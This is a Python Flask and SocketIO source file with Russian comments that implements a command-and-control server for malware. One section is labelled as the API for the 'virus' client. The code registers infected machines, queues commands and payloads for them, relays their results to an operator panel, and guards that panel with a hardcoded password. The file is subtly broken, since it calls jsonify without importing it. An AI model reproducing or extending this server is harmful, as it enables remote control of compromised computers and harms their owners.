import os
import json
import time
from flask import Flask, render_template, request, session, redirect, url_for
from flask_socketio import SocketIO, emit

# Указываем папку templates
app = Flask(__name__, template_folder='templates')
app.secret_key = "bazax_secret_key_2027"
app.config['MAX_CONTENT_LENGTH'] = 100 * 1024 * 1024

# WebSockets для мгновенной связи
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='eventlet')

PASSWORD = "n2027"
clients = {}
commands_queue = {}

@app.route('/')
def index():
    if not session.get('logged_in'):
        return redirect(url_for('login'))
    # ИСПРАВЛЕНО: теперь ищем panel.html
    return render_template('panel.html')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        if request.form.get('password') == PASSWORD:
            session['logged_in'] = True
            return redirect(url_for('index'))
        return "Неверный пароль, лох"
    return render_template('login.html')

# --- API ДЛЯ КЛИЕНТА (ВИРУСА) ---
@app.route('/api/register', methods=['POST'])
def register():
    data = request.json
    cid = data.get('id')
    clients[cid] = {"id": cid, "os": data.get('os'), "last_seen": time.time()}
    commands_queue[cid] = []
    socketio.emit('update_devices', list(clients.values()))
    return {"status": "ok"}

@app.route('/api/get_command/<cid>', methods=['GET'])
def get_cmd(cid):
    if cid in commands_queue and commands_queue[cid]:
        return jsonify(commands_queue[cid].pop(0))
    return jsonify({"command": "none"})

@app.route('/api/result', methods=['POST'])
def result():
    data = request.json
    socketio.emit('client_result', data)
    return {"status": "ok"}

# --- СОКЕТЫ ДЛЯ ПАНЕЛИ ---
@socketio.on('send_command')
def handle_cmd(data):
    cid = data['client_id']
    if cid in commands_queue:
        commands_queue[cid].append({"command": data['command'], "payload": data.get('payload', '')})
        emit('command_sent', {"status": "ok"})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    socketio.run(app, host='0.0.0.0', port=port)
